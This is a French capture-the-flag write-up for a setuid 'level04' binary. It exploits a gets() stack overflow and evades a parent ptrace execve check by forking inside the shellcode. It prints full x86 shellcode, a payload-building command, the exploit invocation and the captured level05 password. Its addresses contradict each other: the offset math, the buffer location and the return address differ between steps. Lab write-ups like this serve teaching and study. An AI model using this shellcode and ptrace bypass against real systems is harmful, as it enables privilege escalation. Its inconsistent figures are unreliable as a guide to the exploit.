# Level04

## Démarche

1. **Reconnaissance**

   **Permissions / SUID.** Le binaire porte le bit setuid vers l'utilisateur du
   niveau suivant (`level05`) : le process lancé tourne avec un `euid = level05`.
   Comme les credentials sont hérités par `fork` et conservés par `execve`, un
   shell ouvert depuis l'exécutable permet de lire le `.pass` de `level05`.


   Le programme se dédouble avec `fork()` :
   - l'**enfant** lit notre entrée via `gets` (buffer de 32 octets, aucune limite),
   - le **parent** surveille l'enfant via `ptrace` et le **tue** s'il voit `EAX == 11`

2. **Faille**

   Deux vulnérabilités se combinent.

   **a) `gets`  débordement de pile.** `gets(buffer)` écrit sans limite dans un
   buffer de 32 octets. On peut écraser l'adresse de retour. L'offset buffer →
   adresse de retour est mesuré dans gdb :

   ```bash
   gdb -q level04
   (gdb) set follow-fork-mode child
   (gdb) b *0x804875e        # avant call gets
   (gdb) run
   (gdb) p $ebp              # 0xffffd588
   (gdb) p/x $esp+0x20       # buffer = 0xffffd4f0

   # offset = (ebp + 4) - buffer
            = (0xffffd708 + 4 = 0xffffd58c) - 0xffffd4f0
            = 0x9c = 156

   # 156 octets avant d'écraser l'adresse de ret.
   ```


   **b) La surveillance `ptrace` du parent est inefficace.**
    Le parent veut intercepter l'enfant au moment d'un `execve` (EAX == 11). Mais quand un
   processus **tracé** appelle `execve`, le noyau lui envoie un **SIGTRAP** qui
   l'arrête, ce qui réveille le parent → il lit `EAX = 11` → `kill`. Un shellcode
   `execve` direct est donc bloqué (message `no exec() for you`).

   Le point exploitable : **le traçage ne s'hérite pas au `fork`**. Si notre
   shellcode fait lui-même un `fork()`, l'**enfant du fork n'est tracé par
   personne** et peut appeler `execve` librement, sans déclencher de SIGTRAP ni
   le check du parent.

3. **Contournement / implémentation**

   **Stratégie.** Dans le shellcode :
   1. `fork()` ;
   2. le **parent du fork** (toujours tracé) part dans une boucle infinie, inoffensif ;
   3. l'**enfant du fork** (non tracé) exécute `execve("/bin//sh")`.


   **Shellcode (37 octets) :**

   ```x86asm
   ; ---------- fork() ----------
   31 c0            xor eax, eax        ; eax = 0
   b0 02            mov al, 0x02        ; syscall fork (2)
   cd 80            int 0x80            ; eax = 0 (enfant) ou PID (parent)

   ; ---------- branchement ----------
   85 c0            test eax, eax       ; eax == 0 ?
   74 02            jz  +2              ; enfant -> saute vers execve
   eb fe            jmp -2              ; parent -> boucle infinie (inoffensif)

   ; ---------- execve("/bin//sh") ----------  (enfant, non tracé)
   31 c0            xor eax, eax        ; eax = 0 (NULL)
   50               push eax            ; \0 terminateur
   68 2f2f7368      push 0x68732f2f     ; "//sh"
   68 2f62696e      push 0x6e69622f     ; "/bin"
   89 e3            mov ebx, esp        ; ebx -> "/bin//sh"
   50               push eax            ; NULL
   53               push ebx            ; ptr "/bin//sh"
   89 e1            mov ecx, esp        ; ecx -> argv
   31 d2            xor edx, edx        ; edx = 0 (envp = NULL)
   b0 0b            mov al, 0x0b        ; syscall execve (11)
   cd 80            int 0x80            ; execve("/bin//sh", argv, NULL)
   ```

   **Structure du payload (160 octets).** :

   ```
   [ NOP sled 80 ] + [ shellcode 37 ] + [ bourrage 39 ] + [ @ret 4 ]
        0 -> 79          80 -> 116        117 -> 155      156 -> 159
   ```

   - `@ret = 0xffffd6a0` (little-endian `\xa0\xd6\xff\xff`) : pointe dans le sled.
   - Différence : `0xffffd6a0` (buffer) - `0xffffd670` = 0x30 = 48 octets.
   ```console
    0xffffd670  ┌──────────────────┐  début du buffer 
                │   NOP sled       │
    0xffffd6a0  │   ← @ret pointe ICI (octet 48 du sled)
                │  NOP sled (suite)│
    0xffffd6c0  ├──────────────────┤  fin du sled → début du shellcode
                │   shellcode      │
                └──────────────────┘
    ```
    ```
    En visant au milieu du sled, il y a une marge des deux côtés : même si l’adresse réelle bouge de ±40 octets, On atterri quand même sur un \x90, et on glisses jusqu’au shellcode.
    ```

   **Génération du payload :**

   ```bash
   { printf '\x90%.0s' $(seq 1 80); \
     printf '\x31\xc0\xb0\x02\xcd\x80\x85\xc0\x74\x02\xeb\xfe\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31\xd2\xb0\x0b\xcd\x80'; \
     printf 'A%.0s' $(seq 1 39); \
     printf '\x20\xd5\xff\xff'; } > /tmp/final
   ```

   **Exploitation :**

   ```bash
   cat /tmp/final - | ./level04
   # Give me some shellcode, k
   cat /home/users/level05/.pass
   3v8QLcN5SAhPaZZfEasfmXdwyR59ktDEMAwHF3aN
   ```
   ```bash
   cat /home/users/level05/.pass
   ```

   Le `-` de `cat` maintient stdin ouvert pour le shell interactif obtenu.
